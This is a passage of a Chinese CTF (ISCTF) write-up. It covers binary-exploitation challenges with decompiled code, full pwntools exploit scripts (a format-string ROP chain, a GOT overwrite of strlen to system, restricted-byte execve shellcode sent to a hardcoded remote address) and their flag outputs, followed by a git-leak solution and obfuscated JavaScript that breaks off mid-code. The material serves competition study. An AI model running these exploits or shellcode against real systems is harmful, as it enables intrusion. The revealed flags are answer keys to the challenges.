            p.close(); return None, 'gadget'
        if not (6 <= m0 <= 250 and 6 <= m1 <= 250):
            p.close(); return None, 'layout'

        pop_rdi = libc_base + POP_RDI
        retg = libc_base + RET
        binsh = libc_base + BINSH
        system = libc_base + SYSTEM

        chain = [(R - 0x8, pop_rdi), (R, binsh)]
        if R % 16 == 0:
            chain += [(R + 8, retg), (R + 0x10, system)]
        else:
            chain += [(R + 8, system)]

        for addr, val in chain:
            for lo in (0, 4):
                t0, t1 = addr + lo, addr + lo + 2
                v0 = (val >> (lo * 8)) & 0xffff
                v1 = (val >> (lo * 8 + 16)) & 0xffff
                x.add(build_fmt([(t0 & 0xffff, '17$hn'), (t1 & 0xffff, '34$hn')]))
                x.show(x.slot - 1)
                x.add(build_fmt([(v0, '%d$hn' % m0), (v1, '%d$hn' % m1)]))
                x.show(x.slot - 1)

        x.add(build_fmt([((R - 0x18) & 0xffff, '17$hn')]))
        x.show(x.slot - 1)
        s = x.add(build_fmt([((pie + ADD_RSP8) & 0xffff, '%d$hn' % m0)]))
        p.sendline(b'3')
        p.recvuntil(b'> ')
        p.sendline(str(s).encode())

        time.sleep(0.5)
        p.clean(0.5)
        p.sendline(b'echo PWNED_$((40+2)); id; cat /home/ctf/flag /tmp/flag /flag* 2>/dev/null; echo ===END===')
        data = p.recvrepeat(5)
        return p, data
    except EOFError:
        try: p.close()
        except Exception: pass
        return None, 'eof'
    except Exception as e:
        try: p.close()
        except Exception: pass
        return None, repr(e)

def main():
    is_remote = not args.LOCAL
    for i in range(80):
        log.info('attempt %d', i)
        p, data = attempt(is_remote)
        if p is not None:
            if b'PWNED_42' in data:
                log.success('got shell')
                print(data.decode(errors='replace'))
                p.interactive()
                return
            p.close()
    log.failure('exploit failed')


if __name__ == '__main__':
    main()
```

```shell
cat /home/ctf/flag
ISCTF{960d80c7f8f0da384aeb2b87c5008904}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
ISCTF{960d80c7f8f0da384aeb2b87c5008904}
```



### rewrite

#### 题目介绍

> 一个带有多级校验的 64 位程序。请分析程序逻辑，利用其中的格式化字符串漏洞构造利用链，读取服务器上的 flag。

---

#### 解题过程

##### 1. checksec

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/rewrite/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

**分析**

- Linux-amd64
- 无保护

##### 2. sandbox

```shell
seccomp-tools dump ./pwn
```

```shell
R
2
for i in range(256): send(b"\n0")
9999
```

**分析**

- `seccomp-tools`的原理是用`ptrace`启动程序让它正常跑起来，并`trace`目标程序，然后捕获`ptrace`系统调用，从该`syscall`的参数里拿到`struct sock_fprog`原始`BPF`指令数组，`BPF`反汇编成可读的`seccomp`规则也就是`disasm`，最后直接`detach /kill`进程
- 所以我们需要真的等**0x58**秒，然后才有**1/256**的概率，得到沙箱
- 不过我们也可以直接从源码看沙箱
- 也可用绕过这段**gate**
- 不过它这个sandbox是在我们利用完后才启用的，没有多大关系，我们不需要用到沙箱，所以这里就不获取沙箱了

##### 3. ida

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int fd; // [rsp+Ch] [rbp-4h]

  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stderr, 0, 2, 0);
  for ( fd = 3; fd <= 1023; ++fd )
    close(fd);
  run_word_gate();
  run_menu();
  install_orw_sandbox();
  run_stack_pivot();
  return 0;
}
```

```c
int run_word_gate()
{
  size_t v0; // rdx
  int dest; // [rsp+Ch] [rbp-64h] BYREF
  _BYTE src[72]; // [rsp+10h] [rbp-60h] BYREF
  size_t n; // [rsp+58h] [rbp-18h]
  signed __int64 i; // [rsp+60h] [rbp-10h]
  unsigned int seconds; // [rsp+6Ch] [rbp-4h]

  dest = 0;
  seconds = 0;
  puts(&s);
  n = read_line(src, 64);
  if ( (__int64)n <= 0 )
    _exit(0);
  v0 = 4;
  if ( n <= 4 )
    v0 = n;
  memcpy(&dest, src, v0);
  if ( (_BYTE)dest != expected_word_0 )
    fatal("wrong word");
  for ( i = 0; i < (__int64)n; ++i )
    seconds += (2 * i + 1) * (unsigned __int8)src[i];
  puts(&byte_402048);
  sleep(seconds);
  return puts(&byte_402098);
}
```

```c
__int64 run_menu()
{
  __int64 result; // rax
  char nptr[40]; // [rsp+0h] [rbp-30h] BYREF
  int v2; // [rsp+28h] [rbp-8h]
  char v3; // [rsp+2Fh] [rbp-1h]

  v3 = 0;
  do
  {
    puts(&byte_402250);
    puts(&byte_4022BD);
    puts(&byte_4022CE);
    if ( read_line(nptr, 32) <= 0 )
      _exit(0);
    v2 = strtol(nptr, 0, 10);
    if ( v2 == 1 )
    {
      store_note();
    }
    else if ( v2 == 2 )
    {
      leak_libc_return_address();
      v3 = 1;
    }
    result = (unsigned int)(v2 - 1);
  }
  while ( (unsigned int)result <= 0x3E7 || !v3 );
  return result;
}
```

```c
int store_note()
{
  char s1[8]; // [rsp+0h] [rbp-20h] BYREF
  __int64 v2; // [rsp+8h] [rbp-18h]
  __int64 fully; // [rsp+18h] [rbp-8h]

  *(_QWORD *)s1 = 3224119;
  v2 = 0;
  puts(&byte_4020C0);
  read_line(s1, 16);
  if ( strcmp(s1, "0x20") >= 0 )
    return puts(&byte_4020DA);
  puts("rewrite:");
  fully = read_fully(note, 48);
  if ( fully != 48 )
    _exit(0);
  if ( strlen(note) <= 0x30 )
    return puts(&byte_4020F9);
  else
    return puts("too long");
}
```

```c
int leak_libc_return_address()
{
  puts(&byte_402130);
  pass_random_gate();
  printf(note);
  return putchar(10);
}
```

```c
int pass_random_gate()
{
  int result; // eax
  int v1; // [rsp+Ch] [rbp-34h]
  int v2; // [rsp+10h] [rbp-30h]
  char s1[4]; // [rsp+16h] [rbp-2Ah] BYREF
  char v4; // [rsp+1Ah] [rbp-26h]
  char s2[4]; // [rsp+1Bh] [rbp-25h] BYREF
  char v6; // [rsp+1Fh] [rbp-21h]
  char nptr[32]; // [rsp+20h] [rbp-20h] BYREF

  *(_DWORD *)s2 = 0;
  v6 = 0;
  *(_DWORD *)s1 = 0;
  v4 = 0;
  puts(&byte_402112);
  while ( 1 )
  {
    if ( read_line((__int64)nptr, 0x20u) <= 0 )
      _exit(0);
    v2 = random_u32();
    v1 = strtoul(nptr, 0, 10);
    *(_DWORD *)s2 = v2;
    *(_DWORD *)s1 = v1;
    result = strcmp(s1, s2);
    if ( !result )
      break;
    puts(&byte_40211F);
  }
  return result;
}
```

```c
__int64 random_u32()
{
  unsigned int v1; // [rsp+Ch] [rbp-4h] BYREF

  if ( getrandom(&v1, 4, 0) == 4 )
    return v1;
  v1 = getpid();
  return (unsigned int)time(0) ^ v1;
}
```

```c
__int64 run_stack_pivot()
{
  _BYTE v1[16]; // [rsp+0h] [rbp-10h] BYREF

  puts(&byte_4022FB);
  return read_fully(v1, 32);
}
```

```c
ssize_t __fastcall read_fully(__int64 a1, unsigned __int64 a2)
{
  ssize_t v3; // [rsp+10h] [rbp-10h]
  unsigned __int64 i; // [rsp+18h] [rbp-8h]

  for ( i = 0; ; i += v3 )
  {
    if ( i >= a2 )
      return i;
    v3 = read(0, (void *)(i + a1), a2 - i);
    if ( v3 <= 0 )
      break;
  }
  if ( i )
    return i;
  else
    return v3;
}
```

**分析**

- run_word_gate()是门禁，可输入**'R'**通关，但是必须要等最少**0x52(90)**秒

- run_menu()是循环菜单

  菜单行必须**恰好30字节**：

  ```python
  b'2' + b'\x00'*7 + p64(ptr1) + p64(ptr2) + b'\x00'*6 + b'\n'
  ```

  原因：`read_line(buf, 0x20)` 只在 `len+1 < 32` 时继续读，30 字节时刚好把 `\n` 吃掉。
  发 31 字节会把 `\n` 留在 stdin，下一轮菜单读到空行直接 `_exit(0)`。`strtol` 停在 `buf[1]=0`，choice=2。

- run_menu().store_note()可输入**1**进入，**设置note**

- run_menu().leak_libc_return_address()可输入**2**进入，**格式化输出note**，存在fmt

- run_menu().leak_libc_return_address().pass_random_gate()是随机数校验，可**用0绕过**，但是**概率只有1/256**

- install_orw_sandbox()是初始化沙箱

- run_stack_pivot()存在0x20的栈溢出

##### 4. idea

**解题思路**

- `main` → `run_word_gate` → `run_menu`→ `install_orw_sandbox` → `run_stack_pivot`

- 先泄露libc_base

- 然后改strlen@got → system

- 执行system(note)

  ```shell
  note = b'cat /tmp/flag'
  ```

##### 5. exp

```python
from pwn import *
import sys, os, re

context.arch = 'amd64'
context.log_level = os.environ.get('LOG', 'info')

TARGET = sys.argv[1] if len(sys.argv) > 1 else './pwn'
LIBC   = sys.argv[2] if len(sys.argv) > 2 else '/usr/lib/x86_64-linux-gnu/libc.so.6'
CMD    = (sys.argv[3] if len(sys.argv) > 3 else 'cat /flag').encode()

MENU         = bytes.fromhex('e4bda0e68ba5e69c89e58a9b')                  # 你拥有力量
FAIL         = bytes.fromhex('e5a4b1e8b4a5e4ba86e59097efbc9f')            # 失败了吗？
STORE_PROMPT = bytes.fromhex('e5878fe5b091e695b0e9878fe590a72e2e2e2e3a')  # 减少数量吧....:
GATE_PROMPT  = bytes.fromhex('e5bc80e5a78be590a7efbc9a')                  # 开始吧：

PRINTF_GOT = 0x404040
STRLEN_GOT = 0x404038

libc = ELF(LIBC, checksec=False)

def start(target):
    m = re.fullmatch(r'([\w.\-]+):(\d+)', target)
    if m:
        return remote(m.group(1), int(m.group(2)))
    return process(target)

p = start(TARGET)

def expect(delim, timeout=10):
    d = p.recvuntil(delim, timeout=timeout)
    if not d.endswith(delim):
        raise EOFError('expected %r, got %r' % (delim, d[-64:]))
    return d

def store_note(data):
    assert len(data) == 48
    p.sendline(b'1')
    expect(STORE_PROMPT)
    p.sendline(b'0')
    expect(b'rewrite:')
    p.send(data)
    expect(MENU)

def trigger(slot9, slot10, marker):
    line = b'2' + b'\x00' * 7 + p64(slot9) + p64(slot10) + b'\x00' * 6
    assert len(line) == 30
    p.sendline(line)
    expect(GATE_PROMPT)
    tries = 0
    while True:
        tries += 1
        p.sendline(b'0')
        r = p.recvuntil([FAIL, marker], timeout=5)
        if r.endswith(marker):
            break
    log.info('random gate passed after %d tries' % tries)
    data = expect(MENU, timeout=15)
    return data[:-len(MENU)]

log.info('word gate (sleep ~82s)...')
p.sendline(b'R')
expect(MENU, timeout=200)

store_note(b'K%9$s' + b'\x00' * 43)
rest = trigger(PRINTF_GOT, 0, b'K')
assert rest.endswith(b'\n')
printf_addr = u64(rest[:-1].ljust(8, b'\x00'))
libc_base = printf_addr - libc.symbols['printf']
system_addr = libc_base + libc.symbols['system']
strlen_addr = libc_base + libc.symbols['strlen']
assert libc_base & 0xfff == 0, 'bad leak'
log.success('printf=%#x  libc_base=%#x  system=%#x' % (printf_addr, libc_base, system_addr))

assert (strlen_addr >> 32) == (system_addr >> 32), 'high dword differs'
v1, v2 = system_addr & 0xffff, (system_addr >> 16) & 0xffff
(a, _, sa), (b, _, sb) = sorted([(v1, STRLEN_GOT, 9), (v2, STRLEN_GOT + 2, 10)])
assert a > 0
fmt, cnt = b'Y', 1
if a > cnt:
    fmt += b'%1$' + str(a - cnt).encode() + b'c'
    cnt = a
fmt += b'%%%d$hn' % sa
if b > cnt:
    fmt += b'%1$' + str(b - cnt).encode() + b'c'
    cnt = b
fmt += b'%%%d$hn' % sb
log.info('write fmt: %r' % fmt)
assert len(fmt) <= 48
store_note(fmt.ljust(48, b'\x00'))
trigger(STRLEN_GOT, STRLEN_GOT + 2, b'Y')

assert len(CMD) < 48
p.sendline(b'1')
expect(STORE_PROMPT)
p.sendline(b'0')
expect(b'rewrite:')
p.send(CMD.ljust(48, b'\x00'))
out = expect(MENU, timeout=15)

sys.stdout.buffer.write(out[:-len(MENU)])
p.close()
```

```shell
ISCTF{c85e4ed4bc605be7c62b636629ea11d3}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
ISCTF{c85e4ed4bc605be7c62b636629ea11d3}
```



### 边缘回声

#### 题目介绍

> 边缘节点上的消息网关升级到了 v1.4.2。
> 开发者说，输入都经过了 text_mode 校验，之前发现的问题也已经修复。
> 连接这个小网关，看看一帧消息究竟能走多远。

---

#### 解题过程

##### 1. checksec

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/edgeecho-attachment/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

**分析**

- Linux-amd64
- 无保护

##### 2. ida

###### 2.1 code

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int result; // eax
  _WORD buf[2]; // [rsp+Ah] [rbp-200Eh] BYREF
  unsigned __int16 v5; // [rsp+Eh] [rbp-200Ah]
  _BYTE v6[8192]; // [rsp+10h] [rbp-2008h] BYREF

  setbuf(stdin, 0);
  setbuf(stdout, 0);
  setbuf(stderr, 0);
  puts("edgec gateway v1.4.2 ready");
  puts("send a frame:");
  if ( (unsigned int)edgec_read_exact(0, buf, 6u) )
  {
    fwrite("edgec: short header\n", 1u, 0x14u, stderr);
    return 1;
  }
  if ( buf[0] != 3596 )
  {
    fwrite("edgec: bad magic\n", 1u, 0x11u, stderr);
    return 1;
  }
  if ( v5 > 0x2000u )
  {
    fwrite("edgec: oversized frame\n", 1u, 0x17u, stderr);
    return 1;
  }
  if ( v5 && (unsigned int)edgec_read_exact(0, v6, v5) )
  {
    fwrite("edgec: short payload\n", 1u, 0x15u, stderr);
    return 1;
  }
  if ( (unsigned int)edgec_validate_payload(v6, v5) )
    return 1;
  result = edgec_dispatch(buf, v6);
  if ( result )
  {
    fwrite("edgec: dispatch failed\n", 1u, 0x17u, stderr);
    return 1;
  }
  return result;
}
```

```c
__int64 __fastcall edgec_read_exact(int fd, char *buf, size_t nbytes)
{
  size_t v4; // rbx
  ssize_t v5; // rax

  if ( !nbytes )
    return 0;
  v4 = nbytes;
  do
  {
    v5 = read(fd, buf, v4);
    if ( v5 <= 0 )
      return 0xFFFFFFFFLL;
    buf += v5;
    v4 -= v5;
  }
  while ( v4 );
  return 0;
}
```

```c
__int64 __fastcall edgec_validate_payload(char *a1, __int64 a2)
{
  char *v2; // rax

  v2 = &a1[a2];
  if ( !a2 )
    return 0;
  while ( *a1 >= 0 )
  {
    if ( ++a1 == v2 )
      return 0;
  }
  return 0xFFFFFFFFLL;
}
```

```c
__int64 __fastcall edgec_dispatch(__int64 a1, __int64 a2)
{
  int v2; // eax

  v2 = *(unsigned __int8 *)(a1 + 2);
  if ( (unsigned __int8)(v2 - 1) > 4u )
    return 0xFFFFFFFFLL;
  ((void (__fastcall *)(__int64, _QWORD))g_handlers[v2 - 1])(a2, *(unsigned __int16 *)(a1 + 4));
  return 0;
}
```

###### 2.2 data

```assembly
.data:0000000000404060                 public g_handlers
.data:0000000000404060 g_handlers      dq offset edgec_hello   ; DATA XREF: edgec_dispatch+1A↑o
.data:0000000000404060                                         ; edgec_dispatch+24↑r
.data:0000000000404068                 dq offset edgec_query
.data:0000000000404070                 dq offset edgec_render
.data:0000000000404078                 dq offset edgec_sync
.data:0000000000404080                 dq offset edgec_trace
.data:0000000000404088                 align 10h
```

**分析**

- 协议分析

  `main` 先读 6 字节帧头（`objdump` 可见），再按帧头读 payload：

  | 偏移 | 长度 | 含义                                 |
  | ---- | ---- | ------------------------------------ |
  | 0    | 2    | magic，必须为 `0x0e0c`               |
  | 2    | 1    | opcode（1..5）                       |
  | 3    | 1    | 填充                                 |
  | 4    | 2    | payload 长度 `len`，必须 `<= 0x2000` |

  payload 读入 `rsp+0x10` 的 0x2000 栈缓冲区后，先过 `edgec_validate_payload`，再
  `edgec_dispatch` 按 `g_handlers[opcode-1]` 分派。`g_handlers`（0x404060）：

  ```shell
  1 -> edgec_hello   2 -> edgec_query   3 -> edgec_render   4 -> edgec_sync   5 -> edgec_trace
  ```

  `edgec_dispatch` 调用约定：`rdi = payload 指针`，`rsi = len`

- `edgec_trace(payload, len)`

  ```asm
  401570  test rsi,rsi ; len==0 直接返回
  4015a7  call mmap(0, 0x2000, PROT_READ|PROT_WRITE|PROT_EXEC(7), MAP_PRIVATE|MAP_ANONYMOUS(0x22), -1, 0)
  4015c4  memcpy(mmap_addr, payload, min(len, 0x2000))
  4015f4  call rax                    ; 直接执行 payload
  ```

  即 open 了 RWX 内存并跳转执行，无需栈溢出即可拿 shell。

- `edgec_validate_payload`（0x401670）逐字节检查：

  ```asm
  401689  cmp  BYTE PTR [rdi], 0
  40168c  jns  401680        ; SF=0 才通过 => 每个字节必须 < 0x80
  ```

  也就是禁止所有 `0x80~0xff` 字节。由此不能使用 `mov r/m, r`（0x89/0x8b）、
  `xor reg,reg`（modrm 0xc0+）、`lea`（0x8d）、`movabs`（0xb8）等。

  可用指令子集恰好足够写 `execve("/bin/sh", NULL, NULL)`：

  - `push imm32`（`68`）/ `push imm8`（`6a`）/ `pop reg`（`58~5f`）→ 32 位立即数可全 < 0x80，且能构造字符串；
  - `add dword [rsp+disp8], eax`（`01 44 24 xx`）→ 替代不可用的 `mov [mem], eax`，对事先清零的栈槽做加法写入，等价于存储；
  - `push rsp; pop rdi` / `push 0; pop rsi/rdx` → 设置寄存器；
  - `syscall`（`0f 05`）→ 触发 execve。

  注意 `push imm32` 在 64 位下会符号扩展补 4 个 `\0`，所以不能沿用经典的两段
  `push "/bin"` + `push "//sh"`，否则字符串被提前截断。这里改为先 `push 0` 得到
  8 字节清零槽，再用 `add [rsp]` / `add [rsp+4]` 精确拼出 `"/bin/sh\0"`

##### 3. shellcode

```assembly
6a 00                 push 0
68 2f 62 69 6e        push 0x6e69622f       ; "/bin"
58                    pop rax
01 44 24 00           add dword [rsp], eax  ; [rsp] = "/bin"
68 2f 73 68 00        push 0x0068732f       ; "/sh\0"
58                    pop rax
01 44 24 04           add dword [rsp+4], eax; [rsp+4] = "/sh\0" => "/bin/sh"
54                    push rsp
5f                    pop rdi               ; rdi -> "/bin/sh"
6a 00 5e              push 0 ; pop rsi       ; argv = NULL
6a 00 5a              push 0 ; pop rdx       ; envp = NULL
6a 3b 58              push 0x3b ; pop rax    ; rax = 59 (execve)
0f 05                 syscall
```

##### 4. exp

```python
from pwn import *

context.arch = 'amd64'

shellcode = bytes([
    0x6a, 0x00,
    0x68, 0x2f, 0x62, 0x69, 0x6e,
    0x58,
    0x01, 0x44, 0x24, 0x00,
    0x68, 0x2f, 0x73, 0x68, 0x00,
    0x58,
    0x01, 0x44, 0x24, 0x04,
    0x54, 0x5f,
    0x6a, 0x00, 0x5e,
    0x6a, 0x00, 0x5a,
    0x6a, 0x3b, 0x58,
    0x0f, 0x05,
])
assert all(b < 0x80 for b in shellcode)

def frame(payload):
    return b'\x0c\x0e' + bytes([5, 0]) + p16(len(payload)) + payload

io = remote('110.42.47.164', 28206)
io.recvuntil(b'send a frame:\n')
io.send(frame(shellcode))
io.sendline(b'cat /flag')
io.interactive()
```

```shell
send a frame:
trace: probing
$ cat /flag
ISCTF{15b988e4eb997ab84aba13cbab4fec50}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
ISCTF{15b988e4eb997ab84aba13cbab4fec50}
```



## Web



### git_leak

#### 题目介绍

> ✨ 小心哦！粗心的开发小哥着急上线项目，忘记删掉藏着小秘密的 .git文件夹啦！
> Git 仓库里保存着项目的版本记录，说不定藏着我们想要的 flag。
> 快来找找源码里隐藏的线索，把 flag 挖掘出来吧！

---

#### 解题过程

##### 1. 查看题目

```shell
git diff
```

```shell
diff --git a/index.php b/index.php
index 7f763c6..2dda52f 100644
--- a/index.php
+++ b/index.php
@@ -1,5 +1,4 @@
 <?php
-//flag:ISCTF{Git_136c_1s_34sy_s1gn}
 echo "<h1>欢迎来到ISCTF签到页面</h1>";
 echo "<p>这里什么都没有喔~</p>";
 ?>
\ No newline at end of file
```

---

#### 题目答案

##### Flag

```flag
ISCTF{Git_136c_1s_34sy_s1gn}
```



### Break Here

#### 题目介绍

> 访问题目首页，获取本题的 flag
>
> flag格式：ISCTF{...}

---

#### 解题过程

##### 1. 查看源码

```js
(function (_0x5082cb, _0x5cd85b) {
    const a0_0x267ff3 = {
            _0x4f05ba: 0x1f2,
            _0x3cbbb0: 0x1de,
            _0x3f08df: 0x1d4,
            _0x2fae9a: 0x1d5,
            _0x5cdf90: 0x1f1,
            _0x50cd76: 0x1f8,
            _0x218b9c: 0x1f7,
            _0x2fc570: 0x1fa
        }, _0x24e71f = a0_0x4d91, _0x2303e6 = a0_0x4d91, _0x4493fe = _0x5082cb();
    while (!![]) {
        try {
            const _0x42dbf9 = -parseInt(_0x24e71f(a0_0x267ff3._0x4f05ba)) / (-0xfab * -0x2 + 0x1 * -0xb6b + -0x13ea) + -parseInt(_0x24e71f(a0_0x267ff3._0x3cbbb0)) / (0x24ee + -0x264 + 0x1 * -0x2288) * (-parseInt(_0x24e71f(0x1d6)) / (-0x110e * -0x1 + 0x15db + -0x26e6)) + parseInt(_0x24e71f(0x1e6)) / (0x1673 * 0x1 + 0x22 + 0x6d * -0x35) * (-parseInt(_0x2303e6(a0_0x267ff3._0x3f08df)) / (0x2d5 + -0xc23 + 0x953)) + -parseInt(_0x2303e6(a0_0x267ff3._0x2fae9a)) / (-0x344 + 0x3e3 + 0x9 * -0x11) + parseInt(_0x24e71f(0x1f5)) / (-0xde8 + -0x463 + 0x1252) + -parseInt(_0x24e71f(a0_0x267ff3._0x5cdf90)) / (0x1 * 0x26b + 0x2678 + -0x1 * 0x28db) * (-parseInt(_0x2303e6(a0_0x267ff3._0x50cd76)) / (0x1f29 + 0x1 * -0x1f35 + -0x7 * -0x3)) + -parseInt(_0x24e71f(a0_0x267ff3._0x218b9c)) / (-0x7 * -0x382 + 0x2570 + -0x632 * 0xa) * (parseInt(_0x2303e6(a0_0x267ff3._0x2fc570)) / (-0x10d2 + 0x58 * -0x5e + 0x1 * 0x312d));
            if (_0x42dbf9 === _0x5cd85b)
                break;
            else
                _0x4493fe['push'](_0x4493fe['shift']());
        } catch (_0x150b9a) {
            _0x4493fe['push'](_0x4493fe['shift']());
        }
    }
}(a0_0x5167, 0xfa701 + -0x2 * 0x2e9f4 + 0x355 * 0x127), ((() => {
    'use strict';
    const a0_0x374a93 = {
            _0x1e0688: 0x1f4,
            _0x53cf1d: 0x1e8,
            _0x2932e9: 0x1f4,
            _0x42dc41: 0x1db
        }, a0_0x22e37a = {
            _0x147d3f: 0x1da,
            _0x5a0688: 0x1fb,
            _0x891814: 0x1ee,
            _0x2cb757: 0x1ef,
            _0x213561: 0x1fc,
            _0x166f34: 0x1e9
        }, a0_0x16a1c2 = {
            _0x7d92e9: 0x1e1,
            _0x3ea41d: 0x1e2
        }, a0_0x53d8f4 = {
            _0x134cfe: 0x1e5,
            _0x530dd9: 0x1e5,
            _0x3c21f4: 0x1ed
        }, a0_0xe4b5e4 = {
            _0x540b36: 0x1df,
            _0xad10a6: 0x1e5,
            _0x286735: 0x1ed,
            _0x877bc6: 0x1d8
        }, _0x14f57f = a0_0x4d91, _0x58024a = a0_0x4d91;
    const _0x25ae27 = document['getEl' + _0x14f57f(a0_0x374a93._0x1e0688) + 'ById'](_0x58024a(0x1f3) + 's'), _0x20cd04 = document[_0x14f57f(a0_0x374a93._0x53cf1d) + _0x58024a(a0_0x374a93._0x2932e9) + _0x58024a(0x1f9)](_0x14f57f(0x1d7)), _0x49d0a7 = {
            'sid': '',
            'enc': '',
            'txt': '',
            'ok': ![]
        };
    function _0x1000f1(_0x465b79) {
        const _0x28dcf2 = _0x58024a, _0x272837 = _0x58024a;
        let _0x108d68 = 0x9b8d723d + 0xa53c27ab + -0x77f91b * 0x199;
        const _0xfe3b5f = _0x465b79 + (_0x28dcf2(a0_0xe4b5e4._0x540b36) + 'f');
        for (let _0x3916b6 = -0x1063 + -0x72 * -0x2c + -0x335; _0x3916b6 < _0xfe3b5f[_0x28dcf2(a0_0xe4b5e4._0xad10a6) + 'h']; _0x3916b6++) {
            _0x108d68 ^= _0xfe3b5f[_0x272837(a0_0xe4b5e4._0x286735) + 'odeAt'](_0x3916b6), _0x108d68 = Math[_0x272837(a0_0xe4b5e4._0x877bc6)](_0x108d68, -0x13a0020 + 0x95bff3 + 0x4 * 0x691070) >>> 0x3ee * 0x1 + -0x237 * -0x9 + -0x17dd;
        }
        const _0x5f1b47 = new Uint8Array(0x1d9e + 0x1f10 * 0x1 + -0x3c9e);
        for (let _0x409338 = 0x1968 + -0x231a * 0x1 + -0x1 * -0x9b2; _0x409338 < _0x5f1b47['lengt' + 'h']; _0x409338++) {
            _0x108d68 ^= _0x108d68 << -0x4c + -0x4cf * -0x1 + 0x2 * -0x23b, _0x108d68 >>>= 0x14e4 + -0x2f * 0x7c + 0x1e0, _0x108d68 ^= _0x108d68 >>> -0x905 * -0x1 + -0x2 * -0x1ed + -0xcce, _0x108d68 >>>= -0x569 + -0x1478 + 0x5 * 0x52d, _0x108d68 ^= _0x108d68 << -0x1501 * 0x1 + 0x18ca + -0xf1 * 0x4, _0x108d68 >>>= 0x10b7 + 0xfe * 0x23 + -0x3371, _0x5f1b47[_0x409338] = _0x108d68 & 0x52 + -0x1de0 * 0x1 + 0x2c7 * 0xb;
        }
        return _0x5f1b47;
    }
    function _0x4daeb8(_0x4958d8, _0x445226) {
        const _0x8a0030 = _0x58024a, _0x58b51f = _0x58024a, _0x688da7 = atob(_0x4958d8), _0x370b75 = _0x1000f1(_0x445226), _0x3d79a4 = new Uint8Array(_0x688da7[_0x8a0030(a0_0x53d8f4._0x134cfe) + 'h']);
        for (let _0x31d42b = -0x49 + -0x77d + 0x7c6; _0x31d42b < _0x688da7[_0x58b51f(a0_0x53d8f4._0x530dd9) + 'h']; _0x31d42b++) {
            _0x3d79a4[_0x31d42b] = _0x688da7[_0x8a0030(a0_0x53d8f4._0x3c21f4) + _0x8a0030(0x1ea)](_0x31d42b) ^ _0x370b75[_0x31d42b % _0x370b75[_0x8a0030(0x1e5) + 'h']] ^ _0x31d42b * (0x1 * 0x306 + 0x2 * -0x9b1 + 0x107b) + (-0x2 * -0x74f + -0x1c82 + 0x1 * 0xdf5) & -0x140d + -0x2207 + 0x3713;
        }
        return new TextDecoder(_0x58b51f(0x1e4))[_0x8a0030(0x1eb) + 'e'](_0x3d79a4);
    }
    async function _0x1eb8c6() {
        const _0x255f9d = _0x14f57f, _0x6cfcdc = _0x14f57f, _0x587c89 = await fetch(_0x255f9d(0x1f0) + _0x6cfcdc(a0_0x16a1c2._0x7d92e9) + 'me', { 'cache': _0x255f9d(a0_0x16a1c2._0x3ea41d) + _0x255f9d(0x1d9) });
        if (!_0x587c89['ok'])
            throw new Error(_0x6cfcdc(0x1e1) + 'me');
        return _0x587c89[_0x255f9d(0x1dd)]();
    }
    async function _0x45e51f() {
        const _0x3de9c2 = _0x58024a, _0xcc1d8a = _0x58024a;
        try {
            _0x20cd04[_0x3de9c2(0x1ec) + _0xcc1d8a(0x1e9)] = !![], _0x25ae27[_0xcc1d8a(0x1fd) + _0xcc1d8a(a0_0x22e37a._0x147d3f) + 't'] = _0x3de9c2(0x1e7);
            const _0x510022 = await _0x1eb8c6();
            _0x49d0a7['sid'] = _0x510022['s'], _0x49d0a7[_0xcc1d8a(a0_0x22e37a._0x5a0688)] = _0x510022['t'];
            const _0x2cf7f9 = _0x4daeb8(_0x49d0a7[_0xcc1d8a(0x1fb)], _0x49d0a7[_0x3de9c2(a0_0x22e37a._0x891814)]);
            _0x49d0a7[_0x3de9c2(a0_0x22e37a._0x2cb757)] = _0x2cf7f9, window[_0x3de9c2(a0_0x22e37a._0x213561)](_0x2cf7f9), _0x25ae27['textC' + 'onten' + 't'] = _0x3de9c2(0x1e3);
        } catch (_0x182aa5) {
            _0x25ae27['textC' + _0xcc1d8a(0x1da) + 't'] = '校验失败';
        } finally {
            _0x20cd04[_0x3de9c2(0x1ec) + _0xcc1d8a(a0_0x22e37a._0x166f34)] = ![];
        }
    }
    _0x20cd04[_0x14f57f(a0_0x374a93._0x42dc41) + _0x58024a(0x1e0) + _0x58024a(0x1dc) + 'r'](_0x58024a(0x1f6), _0x45e51f), _0x45e51f();
})()));
function a0_0x4d91(_0x2f5750, _0x268ca6) {
    _0x2f5750 = _0x2f5750 - (0xe2 * -0x17 + -0x122e * -0x1 + -0x2c * -0x17);
    const _0x2dbf55 = a0_0x5167();
    let _0x24c3cf = _0x2dbf55[_0x2f5750];
    if (a0_0x4d91['MCmMKa'] === undefined) {
        var _0x2aafde = function (_0x3512d6) {
            const _0x32c4f7 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';
            let _0x3c5842 = '', _0x37bb6d = '';
            for (let _0x1a2a2c = 0xb5 * 0x35 + -0xe21 + -0x1758, _0x4187ce, _0xce5243, _0x37b35b = 0xc9f + -0x8 * 0x373 + -0xef9 * -0x1; _0xce5243 = _0x3512d6['charAt'](_0x37b35b++); ~_0xce5243 && (_0x4187ce = _0x1a2a2c % (-0x58f * 0x1 + -0x17f5 + 0x12 * 0x1a4) ? _0x4187ce * (0x3ee * 0x1 + -0x237 * -0x9 + -0x179d) + _0xce5243 : _0xce5243, _0x1a2a2c++ % (0x1d9e + 0x1f10 * 0x1 + -0x3caa)) ? _0x3c5842 += String['fromCharCode'](0x1968 + -0x231a * 0x1 + -0x1 * -0xab1 & _0x4187ce >> (-(-0x4c + -0x4cf * -0x1 + 0x1 * -0x481) * _0x1a2a2c & 0x14e4 + -0x2f * 0x7c + 0x1e6)) : -0x905 * -0x1 + -0x2 * -0x1ed + -0xcdf) {
                _0xce5243 = _0x32c4f7['indexOf'](_0xce5243);
